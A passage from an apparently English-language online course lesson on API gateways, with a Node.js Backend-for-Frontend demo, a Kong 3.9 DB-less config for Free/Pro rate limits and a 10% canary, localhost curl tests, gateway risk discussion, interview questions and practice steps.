<p><em>(Real single run measured on the authoring machine: macOS arm64, Node v22.23.3 — p95 timings vary on your machine.)</em> Notice how four separate operational needs clicked together without changing a single line of business logic inside <code>quoteV1</code>: Free hit <code>429</code> on call #3 inside the 60-second window with a computed <code>Retry-After=60s</code> while Pro stayed green; revoking the leaked Free key cut it off immediately with <code>401</code>; 10% canary sent exactly 2 of 20 calls to <code>quotes-v2</code>, and <strong>after seeing <code>500</code>, we actively set canary back to <code>0%</code> (a manual or CI/CD action — neither this script nor Kong OSS upstream weights roll back automatically on 5xx spikes)</strong>; and the gateway&#39;s own access log already gave us a per-consumer breakdown of <code>200</code>, <code>401</code>, <code>429</code>, <code>5xx</code> and <code>p95</code> latency. Here <strong><code>p95</code> = 95% of requests are faster than or equal to this value</strong> — note that with only 4 samples (such as <code>free-student</code>), <code>p95</code> is simply the single largest value.</p>

<p><strong>Demo 2 — Backend-for-Frontend (BFF): 1 slim mobile request vs 3 chatty direct service calls.</strong> Save as <code>chay/api-gateway-0-9-bat-dau-khi-nao-can/02-bff-vs-chatty-mobile.mjs</code>. Three backend services (<code>labs-node</code>, <code>bookings-spring</code>, <code>notifications-node</code>) each simulate 20–30 ms of work and return extra internal fields that a mobile home screen does not need:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/api-gateway-0-9-bat-dau-khi-nao-can/02-bff-vs-chatty-mobile.mjs</span>
<span class="tok-comment">// Run with Node 22+: node chay/api-gateway-0-9-bat-dau-khi-nao-can/02-bff-vs-chatty-mobile.mjs</span>
import http from 'node:http';

const PORT_BFF = 21415;
const PORT_LABS = 21416;
const PORT_BOOKINGS = 21417;
const PORT_NOTIF = 21418;
const UPSTREAM_TIMEOUT_MS = 120;

const delay = (ms) =&gt; new Promise((r) =&gt; setTimeout(r, ms));
let notifSlow = false;

<span class="tok-comment">// 3 independent services (each returns extra internal fields a phone screen does not need)</span>
const labsService = http.createServer(async (req, res) =&gt; {
  await delay(25);
  res.writeHead(200, { 'Content-Type': 'application/json' });
  res.end(JSON.stringify({
    service: 'labs-node',
    internalAuditCode: 'AUD-9910-LABS',
    rooms: [
      { id: 'R1', name: 'Lab-IoT-202', capacity: 30, hardwareInventory: ['esp32', 'oscilloscope', 'sensor-kit'] },
      { id: 'R2', name: 'Lab-AI-305', capacity: 25, hardwareInventory: ['gpu-node-01', 'camera-rig'] },
    ],
  }));
});

const bookingsService = http.createServer(async (req, res) =&gt; {
  await delay(30);
  res.writeHead(200, { 'Content-Type': 'application/json' });
  res.end(JSON.stringify({
    service: 'bookings-spring',
    dbReplicaHost: 'pg-read-02.internal',
    upcoming: [
      { bookingId: 'BK-104', roomName: 'Lab-IoT-202', slot: '14:00-16:00', createdByIp: '10.0.1.44' },
    ],
  }));
});

const notifService = http.createServer(async (req, res) =&gt; {
  await delay(notifSlow ? 300 : 20);
  if (res.writableEnded || req.destroyed) return;
  res.writeHead(200, { 'Content-Type': 'application/json' });
  res.end(JSON.stringify({
    service: 'notifications-node',
    queuePartition: 4,
    unreadCount: 2,
    latestTitle: 'Booking BK-104 da duoc duyet',
  }));
});

async function fetchJson(url) {
  const r = await fetch(url, { signal: AbortSignal.timeout(UPSTREAM_TIMEOUT_MS) });
  if (!r.ok) throw new Error(&#96;Upstream HTTP &#36;{r.status}&#96;);
  return r.json();
}

<span class="tok-comment">// Gateway / BFF: 1 mobile endpoint with timeout + Promise.allSettled for graceful degradation</span>
const bffGateway = http.createServer(async (req, res) =&gt; {
  if (req.url !== '/mobile/home') {
    res.writeHead(404, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({ error: 'Not found' }));
    return;
  }
  try {
    const [labsRes, bookingsRes, notifRes] = await Promise.allSettled([
      fetchJson(&#96;http://127.0.0.1:&#36;{PORT_LABS}/rooms&#96;),
      fetchJson(&#96;http://127.0.0.1:&#36;{PORT_BOOKINGS}/upcoming&#96;),
      fetchJson(&#96;http://127.0.0.1:&#36;{PORT_NOTIF}/unread&#96;),
    ]);

    <span class="tok-comment">// Core data (labs, bookings) failed or timed out -&gt; return 504 or 502</span>
    if (labsRes.status === 'rejected' || bookingsRes.status === 'rejected') {
      const err = labsRes.status === 'rejected' ? labsRes.reason : bookingsRes.reason;
      const code = err?.name === 'TimeoutError' ? 504 : 502;
      res.writeHead(code, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ error: 'Core upstream unavailable' }));
      return;
    }

    const labs = labsRes.value;
    const bookings = bookingsRes.value;
    <span class="tok-comment">// Non-critical notifications timed out -&gt; still return 200 with unreadAlerts = null</span>
    const notif = notifRes.status === 'fulfilled' ? notifRes.value : null;

    const mobilePayload = {
      openRooms: labs.rooms.map((x) =&gt; x.name),
      nextBooking: {
        room: bookings.upcoming[0].roomName,
        slot: bookings.upcoming[0].slot,
      },
      unreadAlerts: notif ? notif.unreadCount : null,
    };
    res.writeHead(200, {
      'Content-Type': 'application/json',
      'X-BFF-Upstream-Calls': '3',
      'X-BFF-Degraded': notif ? 'none' : 'notifications',
    });
    res.end(JSON.stringify(mobilePayload));
  } catch {
    res.writeHead(502, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({ error: 'Unexpected BFF error' }));
  }
});

const listen = (srv, port) =&gt; new Promise((ok) =&gt; srv.listen(port, '127.0.0.1', ok));
const close = (srv) =&gt; new Promise((ok) =&gt; srv.close(ok));
const guard = setTimeout(() =&gt; { console.error('Timeout guard'); process.exit(1); }, 15_000);
guard.unref();

try {
  await Promise.all([
    listen(labsService, PORT_LABS),
    listen(bookingsService, PORT_BOOKINGS),
    listen(notifService, PORT_NOTIF),
    listen(bffGateway, PORT_BFF),
  ]);

  <span class="tok-comment">// Way 1: Mobile app calls all 3 services directly one after another (no BFF)</span>
  const t1 = performance.now();
  const r1 = await (await fetch(&#96;http://127.0.0.1:&#36;{PORT_LABS}/rooms&#96;)).text();
  const r2 = await (await fetch(&#96;http://127.0.0.1:&#36;{PORT_BOOKINGS}/upcoming&#96;)).text();
  const r3 = await (await fetch(&#96;http://127.0.0.1:&#36;{PORT_NOTIF}/unread&#96;)).text();
  const directMs = Math.round(performance.now() - t1);
  const directBytes = Buffer.byteLength(r1) + Buffer.byteLength(r2) + Buffer.byteLength(r3);

  console.log('=== Cach 1: Dien thoai goi truc tiep 3 service tuan tu (khong co BFF) ===');
  console.log(&#96;So luot goi tu app: 3 | Tong kich thuoc JSON: &#36;{directBytes} bytes | Thoi gian (localhost): &#36;{directMs}ms&#96;);

  <span class="tok-comment">// Way 2: Mobile app calls 1 BFF endpoint (/mobile/home)</span>
  const t2 = performance.now();
  const bffRes = await fetch(&#96;http://127.0.0.1:&#36;{PORT_BFF}/mobile/home&#96;);
  const bffText = await bffRes.text();
  const bffMs = Math.round(performance.now() - t2);
  const bffBytes = Buffer.byteLength(bffText);

  console.log('&#92;n=== Cach 2: Dien thoai goi 1 endpoint BFF (/mobile/home) ===');
  console.log(&#96;So luot goi tu app: 1 | X-BFF-Upstream-Calls: &#36;{bffRes.headers.get('x-bff-upstream-calls')} | Kich thuoc JSON: &#36;{bffBytes} bytes | Thoi gian (localhost): &#36;{bffMs}ms&#96;);
  console.log(&#96;Payload gon tra ve dien thoai: &#36;{bffText}&#96;);

  <span class="tok-comment">// Way 3: Non-critical notification service times out -&gt; BFF still returns 200 with unreadAlerts=null</span>
  notifSlow = true;
  const degRes = await fetch(&#96;http://127.0.0.1:&#36;{PORT_BFF}/mobile/home&#96;);
  const degText = await degRes.text();
  console.log('&#92;n=== Cach 3: Service thong bao timeout (&gt;120ms) -&gt; BFF ha cap em ===');
  console.log(&#96;HTTP &#36;{degRes.status} [X-BFF-Degraded=&#36;{degRes.headers.get('x-bff-degraded')}] | Payload: &#36;{degText}&#96;);
} finally {
  clearTimeout(guard);
  await Promise.all([close(bffGateway), close(labsService), close(bookingsService), close(notifService)]);
}</code></pre>

<pre><code class="language-bash">node chay/api-gateway-0-9-bat-dau-khi-nao-can/02-bff-vs-chatty-mobile.mjs</code></pre>
<div class="out">=== Cach 1: Dien thoai goi truc tiep 3 service tuan tu (khong co BFF) ===
So luot goi tu app: 3 | Tong kich thuoc JSON: 556 bytes | Thoi gian (localhost): 94ms

=== Cach 2: Dien thoai goi 1 endpoint BFF (/mobile/home) ===
So luot goi tu app: 1 | X-BFF-Upstream-Calls: 3 | Kich thuoc JSON: 117 bytes | Thoi gian (localhost): 35ms
Payload gon tra ve dien thoai: {"openRooms":["Lab-IoT-202","Lab-AI-305"],"nextBooking":{"room":"Lab-IoT-202","slot":"14:00-16:00"},"unreadAlerts":2}

=== Cach 3: Service thong bao timeout (&gt;120ms) -&gt; BFF ha cap em ===
HTTP 200 [X-BFF-Degraded=notifications] | Payload: {"openRooms":["Lab-IoT-202","Lab-AI-305"],"nextBooking":{"room":"Lab-IoT-202","slot":"14:00-16:00"},"unreadAlerts":null}</div>

<p><em>(Real single run measured on the authoring machine: macOS arm64, Node v22.23.3 — timings vary on your machine.)</em> On one mobile home screen, BFF cut client calls from <strong>3 to 1</strong>, trimmed payload size from <strong>556 bytes to 117 bytes</strong> (hiding internal metadata like <code>dbReplicaHost</code> and <code>createdByIp</code>), and degraded gracefully to <code>200</code> with <code>unreadAlerts: null</code> when the non-critical notification service timed out past 120 ms. <strong>Be careful reading the localhost timings (<code>94 ms</code> vs <code>35 ms</code>):</strong> that gap happens only because Way 1 called the three services sequentially while Way 2 used <code>Promise.allSettled</code> on localhost — a mobile app calling services directly can also issue parallel calls, so those localhost numbers do <em>not</em> by themselves prove BFF is faster. The real latency advantage of BFF shows up when the phone-to-server link has high latency (which this localhost demo does not simulate) — especially when calls depend on each other (requiring multiple sequential round trips over 4G) — combined with fewer client connections and a slim payload. In production (as we build in <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-4-4-bff-gop">Lesson 4.4</a>), you keep Kong focused on routing/auth/quotas and route <code>/mobile/*</code> to a thin Node.js/Spring BFF service sitting behind Kong.</p>

<p><strong>Layer 2 — The equivalent Kong OSS <code>kong:3.9</code> declarative YAML (DB-less mode):</strong> in open-source <code>kong:3.9</code>, you achieve tiered Free/Pro quotas with per-consumer <code>rate-limiting</code> plugins and 10% canary routing with upstream target <code>weight</code> (note: the dedicated <code>canary</code> plugin belongs to paid Kong editions, so OSS uses weighted targets). Before reading the YAML, here is a one-line map of each Kong concept used in it:</p>
<ul>
  <li><strong><code>DB-less</code>:</strong> Kong runs without PostgreSQL (<code>KONG_DATABASE=off</code>) and loads its entire routing and plugin state from a single declarative YAML file.</li>
  <li><strong><code>upstreams</code> / <code>targets</code>:</strong> a logical pool of backend servers (<code>upstream</code>) containing concrete <code>host:port</code> endpoints (<code>targets</code>) with traffic <code>weight</code>s for load balancing or canary splits.</li>
  <li><strong><code>services</code>:</strong> an entity pointing to a backend (or an <code>upstream</code>) that owns one or more <code>routes</code> matching incoming paths.</li>
  <li><strong><code>strip_path</code>:</strong> when <code>false</code>, Kong keeps the matched path (<code>/api/v1/quote</code>) intact when forwarding to the backend; when <code>true</code>, Kong removes that prefix first.</li>
  <li><strong><code>consumers</code>:</strong> registered API clients/accounts (such as <code>free-student</code> or <code>pro-partner</code>) that hold credentials and per-consumer plugins.</li>
  <li><strong><code>plugins</code>:</strong> reusable gateway modules (<code>key-auth</code>, <code>rate-limiting</code>, <code>file-log</code>) attached globally, per service/route, or per consumer.</li>
</ul>

<p><strong>Important before running Kong + <code>curl</code> on your machine:</strong> Demo 1 above automatically calls <code>close()</code> and exits when finished, so pointing Kong at ports <code>21411</code>/<code>21412</code> without a running backend will return <code>502</code>/<code>503</code> instead of <code>200</code>. Start the small persistent upstream server below in a separate terminal first (binding <code>0.0.0.0</code>, not just <code>127.0.0.1</code>, so Docker containers on both macOS/Windows and Linux can reach it). <em>(The Layer 2 Kong YAML and commands below are not run on the authoring machine — they require Docker and Kong 3.9 on your computer; the equivalent behavior ran in Demo 1 above.)</em></p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/api-gateway-0-9-bat-dau-khi-nao-can/01-quotes-upstreams.mjs</span>
<span class="tok-comment">// Run this in Terminal 1 BEFORE starting Kong 3.9 (keeps 0.0.0.0:21411 &amp; 21412 alive until Ctrl+C)</span>
import http from 'node:http';

const quoteV1 = http.createServer((req, res) =&gt; {
  res.writeHead(200, { 'Content-Type': 'application/json' });
  res.end(JSON.stringify({
    version: 'v1',
    quote: 'Start simple; add a gateway when the pain is real.',
  }));
});

const quoteV2 = http.createServer((req, res) =&gt; {
  res.writeHead(200, { 'Content-Type': 'application/json' });
  res.end(JSON.stringify({
    version: 'v2',
    quote: 'Start simple; add a gateway when the pain is real.',
    tags: ['architecture', 'gateway'],
  }));
});

<span class="tok-comment">// Bind 0.0.0.0 (not only 127.0.0.1) so Kong inside Docker can reach the host on macOS, Windows and Linux</span>
quoteV1.listen(21411, '0.0.0.0', () =&gt; console.log('quotes-v1 listening on 0.0.0.0:21411'));
quoteV2.listen(21412, '0.0.0.0', () =&gt; console.log('quotes-v2 listening on 0.0.0.0:21412'));</code></pre>

<pre><code class="language-yaml"><span class="tok-comment"># kong.yml — Kong OSS 3.9 DB-less: Free/Pro plans + 90/10 canary + access logs</span>
<span class="tok-comment"># (not run on the authoring machine — requires Docker; equivalent behavior ran in Demo 1 above)</span>
_format_version: "3.0"

upstreams:
  - name: quotes-upstream
    targets:
      - target: host.docker.internal:21411
        weight: 90
      - target: host.docker.internal:21412
        weight: 10

services:
  - name: quotes-service
    host: quotes-upstream
    routes:
      - name: quotes-route
        paths:
          - /api/v1/quote
        strip_path: false

consumers:
  - username: free-student
    keyauth_credentials:
      - key: key-free-01
    plugins:
      - name: rate-limiting
        config:
          minute: 2
          policy: local
  - username: pro-partner
    keyauth_credentials:
      - key: key-pro-01
    plugins:
      - name: rate-limiting
        config:
          minute: 30
          policy: local

plugins:
  - name: key-auth
    config:
      key_names:
        - x-api-key
  - name: file-log
    config:
      path: /dev/stdout</code></pre>

<pre><code class="language-bash"><span class="tok-comment"># Terminal 1: start the persistent backends FIRST (keep running)</span>
node chay/api-gateway-0-9-bat-dau-khi-nao-can/01-quotes-upstreams.mjs

<span class="tok-comment"># Terminal 2: start Kong 3.9 DB-less (not run on the authoring machine)</span>
<span class="tok-comment"># On Linux, Docker Compose needs: extra_hosts: ["host.docker.internal:host-gateway"]</span>
<span class="tok-comment"># (with docker run, pass --add-host=host.docker.internal:host-gateway)</span>
docker run --rm --name kong-demo &#92;
  --add-host=host.docker.internal:host-gateway &#92;
  -e KONG_DATABASE=off &#92;
  -e KONG_DECLARATIVE_CONFIG=/kong/kong.yml &#92;
  -v "&#36;(pwd)/kong.yml:/kong/kong.yml:ro" &#92;
  -p 8000:8000 kong:3.9

<span class="tok-comment"># Terminal 3: test against Kong on port 8000</span>
<span class="tok-comment"># 1. Test Free plan (3rd call inside 1 minute returns 429 + Retry-After)</span>
KEY_FREE_01=key-free-01
curl -i -H "x-api-key: &#36;KEY_FREE_01" http://127.0.0.1:8000/api/v1/quote
curl -i -H "x-api-key: &#36;KEY_FREE_01" http://127.0.0.1:8000/api/v1/quote
curl -i -H "x-api-key: &#36;KEY_FREE_01" http://127.0.0.1:8000/api/v1/quote

<span class="tok-comment"># 2. Test Pro plan (higher limit + ~10% of calls land on quotes-v2)</span>
KEY_PRO_01=key-pro-01
curl -i -H "x-api-key: &#36;KEY_PRO_01" http://127.0.0.1:8000/api/v1/quote

<span class="tok-comment"># 3. Test invalid/revoked key (blocked immediately with 401)</span>
KEY_WRONG=key-wrong
curl -i -H "x-api-key: &#36;KEY_WRONG" http://127.0.0.1:8000/api/v1/quote</code></pre>

<p>When you run those <code>curl</code> commands against your local Kong container, you will see <code>HTTP/1.1 200 OK</code> with <code>RateLimit-Limit</code>, <code>RateLimit-Remaining</code> and <code>X-RateLimit-Limit-Minute</code> headers on the first two Free calls; <code>HTTP/1.1 429 Too Many Requests</code> plus <code>Retry-After</code> on the third Free call; <code>HTTP/1.1 401 Unauthorized</code> on the invalid key; roughly 1 out of 10 Pro calls served by <code>quotes-v2</code>; and structured JSON access logs streaming to container stdout ready for a latency/error/429 dashboard.</p>

<h3>What breaks without a gateway — and when a misconfigured gateway bites back</h3>
<p>Understanding both sides of the risk coin makes you far safer on real teams:</p>
<ul>
  <li><strong>What if you sell a multi-service API WITHOUT a gateway?</strong> Every service counts rate limits separately — so a Free user can hammer three services and triple their effective quota. Worse, take a hypothetical example: suppose a partner accidentally commits their API key to a public GitHub repo — the resulting failure falls under <strong>API2 (Broken Authentication)</strong> and <strong>API4 (Unrestricted Resource Consumption)</strong> in the <strong>OWASP API Security Top 10 (2023)</strong>. Without centralized consumer management, revoking that key requires editing environment variables and redeploying every service one by one while the attacker keeps draining your backend. With a gateway, revoking one consumer key cuts off all routes in seconds.</li>
  <li><strong>What if you deploy a gateway carelessly?</strong> A gateway concentrates traffic at a single choke point, giving every config change a huge <strong>blast radius</strong>. Remember the <strong>Meta outage of 04/10/2021</strong> (detailed in Meta Engineering&#39;s official postmortem on 05/10/2021): a routine maintenance command cut connections across Meta&#39;s backbone, an audit tool bug failed to block it, and DNS servers withdrew BGP announcements — taking healthy services offline globally. At your own scale, note that Kong validates syntax before applying a file (a syntax-invalid file is rejected: reloads via <code>/config</code> keep the previous config, and on startup Kong refuses to boot) — the real danger is pushing a <strong>syntactically valid <code>kong.yml</code> with wrong content (accidentally deleting routes or typing the wrong path/upstream)</strong>, which wipes out live routes, or binding Kong&#39;s Admin API (<code>8001</code>) to <code>0.0.0.0</code> on a public VPS, handing attackers full control of your routing table.</li>
</ul>

<div class="pitfall co-tieu-de"><p><strong>Trap — running a canary release without written rollback rules (or clicking changes directly in production).</strong> Shifting 10% of traffic to <code>v2</code> feels safe only if you already know what number forces a rollback (for example, "5xx rate on v2 exceeds 1% for 2 minutes") and you can reset weight to <code>0%</code> in one repeatable Git/CI step. Never start a canary and decide "let us just watch Slack and see how it feels."</p></div>

<h3>How to study this course so it sticks — and the 9-chapter roadmap</h3>
<p>Watching lessons passively feels productive until an interviewer asks you to trace a <code>429</code> or design a canary rollback on a whiteboard. Follow four concrete habits across all nine chapters:</p>
<ol>
  <li><strong>Take the chapters strictly in order:</strong> each chapter&#39;s lab builds directly on top of the gateway you already configured in the previous chapter — routing (Ch 1) → auth (Ch 2) → rate limiting (Ch 3) → cache/BFF (Ch 4) → logs &amp; metrics (Ch 5) → versioning &amp; canary (Ch 6). Skipping ahead leaves missing foundations.</li>
  <li><strong>Type every lab command yourself — predict the expected output BEFORE hitting Enter, then compare:</strong> when your prediction says "200" and the terminal prints "401" or "404", stop and find out why. That exact gap between prediction and reality is where deep debugging skill is formed.</li>
  <li><strong>After finishing every chapter, write exactly two sentences in a <code>NOTES.md</code> file:</strong>
    <ul>
      <li><em>Sentence 1:</em> What problem does this chapter&#39;s feature solve?</li>
      <li><em>Sentence 2:</em> If someone misconfigures it, what breaks?</li>
    </ul>
    <em>Example for Chapter 2 (Auth):</em> "Checking JWTs once at the gateway removes duplicate auth code across Node.js and Spring Boot services; if you forget to enable <code>claims_to_verify: [exp]</code>, forget to strip client-supplied custom headers like <code>X-User-Id</code>, or leave backend ports public, attackers can reuse expired tokens, spoof roles or bypass the gateway completely."
  </li>
  <li><strong>Keep ONE small ongoing project running through the entire course:</strong> pick <em>LabFlow Front Door</em> (Node.js lab-rooms + Spring Boot bookings + notifications) or one of the four variants introduced in <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-0-8-bat-dau-tai-day">Start here (1/2)</a>, and commit every chapter&#39;s milestone into that same Git repository.</li>
</ol>

<p><strong>Prerequisites and where this course sits in your learning path:</strong></p>
<ul>
  <li><strong>Study BEFORE this course:</strong> <a href="/courses/api-design">API Design</a> (HTTP status codes, retries, quotas), <a href="/courses/nginx">Nginx</a> (reverse proxy basics), <a href="/courses/authentication">Authentication</a> (JWT &amp; OAuth fundamentals), and <a href="/courses/docker">Docker</a> (especially Compose in <a href="/courses/docker/learn?lessonSlug=dk-9-1-file-dau-tien">Docker 9.1</a>).</li>
  <li><strong>Study ALONGSIDE or AFTER this course:</strong> <a href="/courses/system-design">System Design</a> (for example <a href="/courses/system-design/learn?lessonSlug=sysd-5-4-dat-dau">System Design 5.4 — Where to block: edge, gateway, or app</a>), <a href="/courses/redis">Redis</a>, <a href="/courses/observability-monitoring">Observability &amp; Monitoring</a>, and <a href="/courses/log-tu-a-den-z">Logs A–Z</a>. After finishing, continue into <a href="/courses/kubernetes">Kubernetes</a> (Ingress &amp; Gateway API — in progress on the platform), <a href="/courses/software-architecture">Software Architecture</a>, <a href="/courses/distributed-systems">Distributed Systems</a> and <a href="/courses/ddos-protection">DDoS Protection</a>. You can also track the big picture on the <a href="/roadmap/backend">Backend roadmap</a> and <a href="/roadmap/system-design">System Design roadmap</a>.</li>
</ul>

<div class="lz-map">
  <div class="lz-node"><span class="lz-badge">W1</span><div class="lz-nbody"><div class="lz-ntitle">Week 1 — Section 0 &amp; Chapter 1 (Why + Routing)</div><div class="lz-nsub">Compare gateway/proxy/LB/mesh (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-0-1-so-sanh">0.1</a>), boot Kong 3.9 with Docker Compose (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-0-2-cai-dat">0.2</a>), route Node.js + Spring Boot in <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-1-4-lab-1">Lab 1.4</a>.</div></div></div>
  <div class="lz-node"><span class="lz-badge">W2</span><div class="lz-nbody"><div class="lz-ntitle">Week 2 — Chapters 2 &amp; 3 (Auth + Rate limiting)</div><div class="lz-nsub">API keys, JWT verification at the door (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-2-2-jwt">2.2</a>), Redis-backed multi-node quotas (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-3-2-redis-cum">3.2</a>) and Free/Pro plans (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-3-3-quota-goi">3.3</a>).</div></div></div>
  <div class="lz-node"><span class="lz-badge">W3</span><div class="lz-nbody"><div class="lz-ntitle">Week 3 — Chapters 4 &amp; 5 (Cache/BFF + Observability)</div><div class="lz-nsub">Response cache (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-4-2-cache">4.2</a>), CORS/timeouts, mobile BFF (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-4-4-bff-gop">4.4</a>), structured logs and Prometheus/Grafana consumer dashboards (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-5-2-metrics">5.2</a>).</div></div></div>
  <div class="lz-node"><span class="lz-badge">W4</span><div class="lz-nbody"><div class="lz-ntitle">Week 4 — Chapters 6 &amp; 7 (Canary + Tool selection)</div><div class="lz-nsub">API versioning, 10% canary &amp; rollback (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-6-2-canary">6.2</a>), passive health checks, and defending Kong vs Nginx/AWS/Apigee/Spring (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-7-4-bang-chon">7.4</a>).</div></div></div>
  <div class="lz-node"><span class="lz-badge">W5</span><div class="lz-nbody"><div class="lz-ntitle">Week 5 — Chapters 8 &amp; 9 (Incidents + Interviews + Capstone)</div><div class="lz-nsub">SPOF &amp; hardening (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-8-1-diem-chet">8.1</a>–<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-8-3-bao-mat-admin">8.3</a>), System Design interview drills (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-9-1-phong-van">9.1</a>) and final production <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-9-2-capstone">Capstone 9.2</a>.</div></div></div>
</div>

<h3>How companies decide and operate in production</h3>
<ul>
  <li><strong>Architecture Decision Record (ADR) before adding a gateway:</strong> engineering teams write down the concrete problem (multiple services, external API plans, mobile BFF) and why plain Nginx is no longer enough before introducing Kong or a cloud gateway.</li>
  <li><strong>Declarative config in Git with peer review:</strong> every route, plan quota and canary weight change lives in Git (<code>kong.yml</code> / <code>decK</code>) and goes through pull-request review like application code.</li>
  <li><strong>Staging verification + post-deploy smoke tests:</strong> changes are tested on staging first before touching production traffic, and teams also run automated post-deploy HTTP smoke tests right after rollout (similar to cuongthai.com&#39;s post-deploy GET smoke test: if a core route returns <code>404</code>, the deploy is marked failed).</li>
  <li><strong>Admin API sealed off the Internet:</strong> port <code>8001</code> stays bound to <code>127.0.0.1</code> or an internal management subnet behind VPN and strict RBAC.</li>
  <li><strong>Per-client revocable keys &amp; per-route SLO alerts:</strong> every external partner has a unique key with an expiry policy, while Prometheus/Grafana alerts track <code>p95</code> latency, <code>5xx</code> error rate and <code>429</code> spikes per route and consumer.</li>
  <li><strong>Pre-written canary rollback criteria:</strong> before shifting even 5–10% to <code>v2</code>, the deployment ticket states the exact error/latency trigger and the one-step rollback command.</li>
</ul>

<h3>What interviewers will ask</h3>
<ol>
  <li><strong>[Intern / Fresher] "Your personal web app has one Express backend and one Next.js frontend on a single VPS. Would you put Kong API Gateway in front of it?"</strong>
    <br /><em>Model answer:</em> No. For a single monolith, plain Nginx already handles HTTPS, static caching and reverse proxying with minimal RAM and zero extra moving parts, while Express middleware handles auth and rate limiting in one codebase. I would introduce Kong only when we split into multiple independent services, support diverse clients needing BFF/separate rules, or expose tiered API plans.
    <br /><em>Follow-up "why":</em> "If your team later adds a separate Spring Boot booking service and a mobile app, what specific problems start hurting on plain Nginx?"
    <br /><em>Common mistake:</em> Saying "yes, to be ready for microservices later" — premature infrastructure increases outage risk and wastes limited VPS resources.</li>
  <li><strong>[Intern / Fresher → 1 year] "A mobile screen needs data from three backend services. Should the mobile app call all three APIs directly or call one BFF endpoint behind the gateway? What is the trade-off?"</strong>
    <br /><em>Model answer:</em> While a mobile app calling services directly can also issue independent requests in parallel, calling one BFF endpoint pays off when the phone-to-server link has high latency (4G/weak Wi-Fi) — especially when calls depend on each other in sequential steps — by collapsing external round trips into one request, trimming response bytes, and hiding internal service URLs/fields. The trade-off is maintaining an extra BFF service that must stay in sync with mobile UI changes and avoid becoming a giant monolith full of business logic.
    <br /><em>Follow-up &amp; answer:</em> "In a BFF call to three services, what should happen if the non-critical notification service times out?" → Set an explicit timeout on every upstream call (for example <code>AbortSignal.timeout</code> in Node.js <code>fetch</code>) and combine them with <code>Promise.allSettled</code> instead of bare <code>Promise.all</code>. When a non-critical service like notifications fails or times out, degrade gracefully: still return HTTP <code>200</code> with the core screen data and set the notification field to <code>null</code>. If a core service required for the screen fails or times out, return HTTP <code>502 Bad Gateway</code> or <code>504 Gateway Timeout</code>.
    <br /><em>Common mistake:</em> Putting complex multi-service JSON joins directly inside Kong Lua scripts instead of a clean, testable BFF service behind the gateway, or calling <code>Promise.all</code> with no timeout so one slow peripheral service breaks the entire screen.</li>
  <li><strong>[1–2 years] "We want to offer a public API with Free (60 req/min) and Pro (600 req/min) plans, and test a v2 service using a 10% canary rollout. How would you wire that at the gateway?"</strong>
    <br /><em>Model answer:</em> Model each customer as a Consumer with its own revocable API key and attach per-consumer rate-limiting limits (backed by Redis when running multiple gateway nodes), returning <code>429</code> with <code>Retry-After</code> and <code>RateLimit-*</code> headers. For the 10% canary, configure an upstream with weighted targets (<code>90</code> on v1, <code>10</code> on v2), watch v2&#39;s 5xx and p95 in gateway logs/metrics, and drop v2 weight to <code>0</code> immediately if error thresholds trip.
    <br /><em>Follow-up "why":</em> "Why is revoking a leaked Free key at the gateway so much safer than checking an API key list inside each microservice?"
    <br /><em>Common mistake:</em> Forgetting Redis when scaling beyond one gateway node, or starting a canary without explicit rollback thresholds.</li>
  <li><strong>[3+ years · Senior / Platform] "A team pushed a bad <code>kong.yml</code> change to production and took down all routes with 404/500 for five minutes. How do you redesign the workflow so one config mistake cannot wipe out production again?"</strong>
    <br /><em>Model answer:</em> Treat gateway config as production code: store declarative YAML in Git, run schema/lint validation and <code>deck diff</code> in CI, require code review, deploy to a staging gateway first and run automated route smoke tests (verifying expected 200/401/429 responses), roll out progressively with fast automated rollback on 5xx spikes, and keep Admin API locked so nobody hot-edits production by hand.
    <br /><em>Follow-up "why":</em> "Why does running three Kong nodes behind a load balancer NOT save you from a bad declarative config sync?"
    <br /><em>Common mistake:</em> Focusing only on high-availability server count while ignoring configuration blast radius and staging validation gates.</li>
</ol>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok"><ol>
<li>Before running anything, read <code>chay/api-gateway-0-9-bat-dau-khi-nao-can/01-free-pro-and-canary.mjs</code> and write down your predicted HTTP status codes for <code>FREE #3</code>, <code>FREE revoked</code>, and how many of the 20 canary calls will hit <code>quotes-v2</code>. Then run <code>node chay/api-gateway-0-9-bat-dau-khi-nao-can/01-free-pro-and-canary.mjs</code> and compare line by line.</li>
<li>Edit <code>CONSUMERS</code> in <code>chay/api-gateway-0-9-bat-dau-khi-nao-can/01-free-pro-and-canary.mjs</code> to add a third plan (<code>key-team-01</code>, <code>id: &#39;team-lab&#39;</code>, <code>plan: &#39;team&#39;</code>, <code>limitPerMin: 10</code>, <code>active: true</code>), add <code>await hit(&#39;TEAM #1&#39;, &#39;key-team-01&#39;);</code> right before step 5 (the mini dashboard), change <code>canaryPercent</code> from <code>10</code> to <code>20</code> in step 3, re-run, and confirm <code>quotes-v2</code> rises from 2 to 4 out of 20 requests and <code>consumer=team-lab</code> appears in the mini dashboard.</li>
<li>Run <code>node chay/api-gateway-0-9-bat-dau-khi-nao-can/02-bff-vs-chatty-mobile.mjs</code> and note the drop in request count and bytes (<code>556 bytes</code> → <code>117 bytes</code>) plus the graceful <code>200</code> degradation in Way 3. Add <code>latestNotification: notif ? notif.latestTitle : null</code> to <code>mobilePayload</code> inside <code>bffGateway</code>, re-run, and verify internal fields like <code>internalAuditCode</code> and <code>dbReplicaHost</code> remain hidden.</li>
